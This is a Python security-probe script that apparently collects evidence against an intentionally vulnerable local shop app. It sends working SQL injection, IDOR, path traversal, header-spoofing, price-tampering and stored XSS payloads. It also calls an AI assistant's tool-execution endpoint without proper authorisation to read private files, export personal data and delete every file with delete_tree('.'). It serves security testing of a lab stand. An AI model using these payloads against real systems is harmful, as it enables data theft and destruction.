"""Reproducible HTTP probes for the intentionally vulnerable Mini Shop.

Run against a locally started service:
    python3 security_probe.py --base http://127.0.0.1:8066
"""

import argparse
import json
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


def call(base, method, path, body=None, headers=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    request_headers = {"Content-Type": "application/json", **(headers or {})}
    request = urllib.request.Request(
        base + path,
        data=data,
        headers=request_headers,
        method=method,
    )
    try:
        response = urllib.request.urlopen(request, timeout=5)
    except urllib.error.HTTPError as exc:
        response = exc
    with response:
        raw = response.read().decode("utf-8", errors="replace")
    try:
        parsed = json.loads(raw)
    except json.JSONDecodeError:
        parsed = raw
    return {
        "request": {
            "method": method,
            "path": path,
            "body": body,
            "headers": request_headers,
        },
        "status": response.status,
        "response": parsed,
    }


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--base", default="http://127.0.0.1:8066")
    parser.add_argument(
        "--out",
        default=str(Path(__file__).resolve().parent.parent / "evidence" / "before" / "http_probe.json"),
    )
    args = parser.parse_args()
    base = args.base.rstrip("/")

    login = call(base, "POST", "/login", {"username": "alice", "password": "learn-alice"})
    alice_token = login["response"]["token"]
    alice = {"X-Token": alice_token}
    staff_login = call(base, "POST", "/login", {"username": "staff", "password": "learn-staff"})
    staff = {"X-Token": staff_login["response"]["token"]}

    results = []

    def record(case_id, title, observed, request_result):
        results.append({
            "id": case_id,
            "title": title,
            "observed": observed,
            **request_result,
        })

    record(
        "P01",
        "IDOR: чужой профиль без аутентификации",
        "GET /profile?id=2 без токена возвращает TEST_BOB (email, address).",
        call(base, "GET", "/profile?id=2"),
    )
    record(
        "P02",
        "SQL injection в /profile через id",
        "id=1 OR 1=1 возвращает оба профиля.",
        call(base, "GET", "/profile?id=" + urllib.parse.quote("1 OR 1=1")),
    )
    record(
        "P03",
        "SQL injection в /profile с UNION SELECT из orders",
        "UNION SELECT читает таблицу orders через /profile.",
        call(
            base,
            "GET",
            "/profile?id=" + urllib.parse.quote("1 UNION SELECT id,owner,product,price FROM orders"),
        ),
    )
    record(
        "P04",
        "SQL injection в /search через q",
        "q=%' OR 1=1 -- возвращает все профили.",
        call(base, "GET", "/search?q=" + urllib.parse.quote("%' OR 1=1 --")),
    )
    record(
        "P05",
        "GET /orders без аутентификации",
        "Возвращаются заказы всех пользователей (alice и bob).",
        call(base, "GET", "/orders"),
    )
    record(
        "P06",
        "Подмена X-Role: staff для /admin/export",
        "Без сессии, но с X-Role: staff экспортируются все ПДн профилей.",
        call(base, "GET", "/admin/export", headers={"X-Role": "staff"}),
    )
    record(
        "P07",
        "IDOR файлов: чек bob через user=bob",
        "Чек TEST_BOB читается без токена и без владения.",
        call(base, "GET", "/files?user=bob&path=receipt.txt"),
    )
    record(
        "P08",
        "Path traversal внутри sandbox: чек bob через ../bob",
        "user=alice&path=../bob/receipt.txt читает чек bob.",
        call(base, "GET", "/files?user=alice&path=../bob/receipt.txt"),
    )
    record(
        "P09",
        "Path traversal внутри sandbox: private/operator-note.txt",
        "user=alice&path=../../private/operator-note.txt читает служебный секрет.",
        call(base, "GET", "/files?user=alice&path=../../private/operator-note.txt"),
    )
    record(
        "P10",
        "Подмена цены заказа клиентом",
        "POST /orders принимает price=1 вместо цены каталога 5000.",
        call(base, "POST", "/orders", {"product": "chair", "price": 1}, alice),
    )
    record(
        "P11",
        "Отрицательная цена заказа",
        "POST /orders принимает price=-100.",
        call(base, "POST", "/orders", {"product": "lamp", "price": -100}, alice),
    )
    record(
        "P12",
        "Stored XSS в отзыве",
        "Отзыв со скриптом сохраняется без аутентификации и выводится без экранирования.",
        call(
            base,
            "POST",
            "/reviews",
            {"product": "chair", "text": "<script>alert('xss')</script>"},
        ),
    )
    record(
        "P13",
        "Просмотр отзывов без экранирования",
        "GET /reviews/view возвращает исходный <script> в HTML.",
        call(base, "GET", "/reviews/view"),
    )
    record(
        "P14",
        "Утечка пароля и токенов через /debug/logs",
        "Журнал доступен без аутентификации и содержит пароль learn-alice и X-Token.",
        call(base, "GET", "/debug/logs"),
    )
    record(
        "P15",
        "SQL injection и IDOR в /assistant/context",
        "order_id=1 OR 1=1 возвращает оба заказа, включая чужой lamp bob.",
        call(base, "GET", "/assistant/context?order_id=" + urllib.parse.quote("1 OR 1=1")),
    )
    record(
        "P16",
        "Прямой вызов assistant/execute без аутентификации: чтение private",
        "Без токена читается private/operator-note.txt.",
        call(
            base,
            "POST",
            "/assistant/execute",
            {"decision": {"tool": "read_file", "arguments": {"path": "private/operator-note.txt"}}},
        ),
    )
    record(
        "P17",
        "Прямой вызов assistant/execute от alice: экспорт всех профилей",
        "Клиент alice получает все ПДн через export_profiles.",
        call(
            base,
            "POST",
            "/assistant/execute",
            {"decision": {"tool": "export_profiles", "arguments": {}}},
            alice,
        ),
    )
    record(
        "P18",
        "Прямой вызов assistant/execute от alice: чтение чужого чека",
        "Клиент alice читает files/bob/receipt.txt.",
        call(
            base,
            "POST",
            "/assistant/execute",
            {"decision": {"tool": "read_file", "arguments": {"path": "files/bob/receipt.txt"}}},
            alice,
        ),
    )
    record(
        "P19",
        "Прямой вызов assistant/execute от alice: удаление private",
        "Клиент alice удаляет private/operator-note.txt.",
        call(
            base,
            "POST",
            "/assistant/execute",
            {"decision": {"tool": "delete_tree", "arguments": {"path": "private/operator-note.txt"}}},
            alice,
        ),
    )
    record(
        "P20",
        "Уничтожение всех файлов стенда через delete_tree('.')",
        "Клиент alice удаляет всё дерево временного sandbox; последующее чтение чека падает.",
        call(
            base,
            "POST",
            "/assistant/execute",
            {"decision": {"tool": "delete_tree", "arguments": {"path": "."}}},
            alice,
        ),
    )
    record(
        "P21",
        "Состояние файлов после delete_tree('.')",
        "Чтение собственного чека возвращает 500: файл уничтожен.",
        call(base, "GET", "/files?user=alice&path=receipt.txt", headers=alice),
    )

    output = {
        "target": base,
        "note": "Synthetic local stand only. Run against a fresh Mini Shop instance; P20 deletes fixture files.",
        "alice_token": alice_token,
        "staff_token": staff_login["response"]["token"],
        "results": results,
    }
    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(output, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    print(f"Saved {len(results)} probe results to {out_path}")


if __name__ == "__main__":
    main()
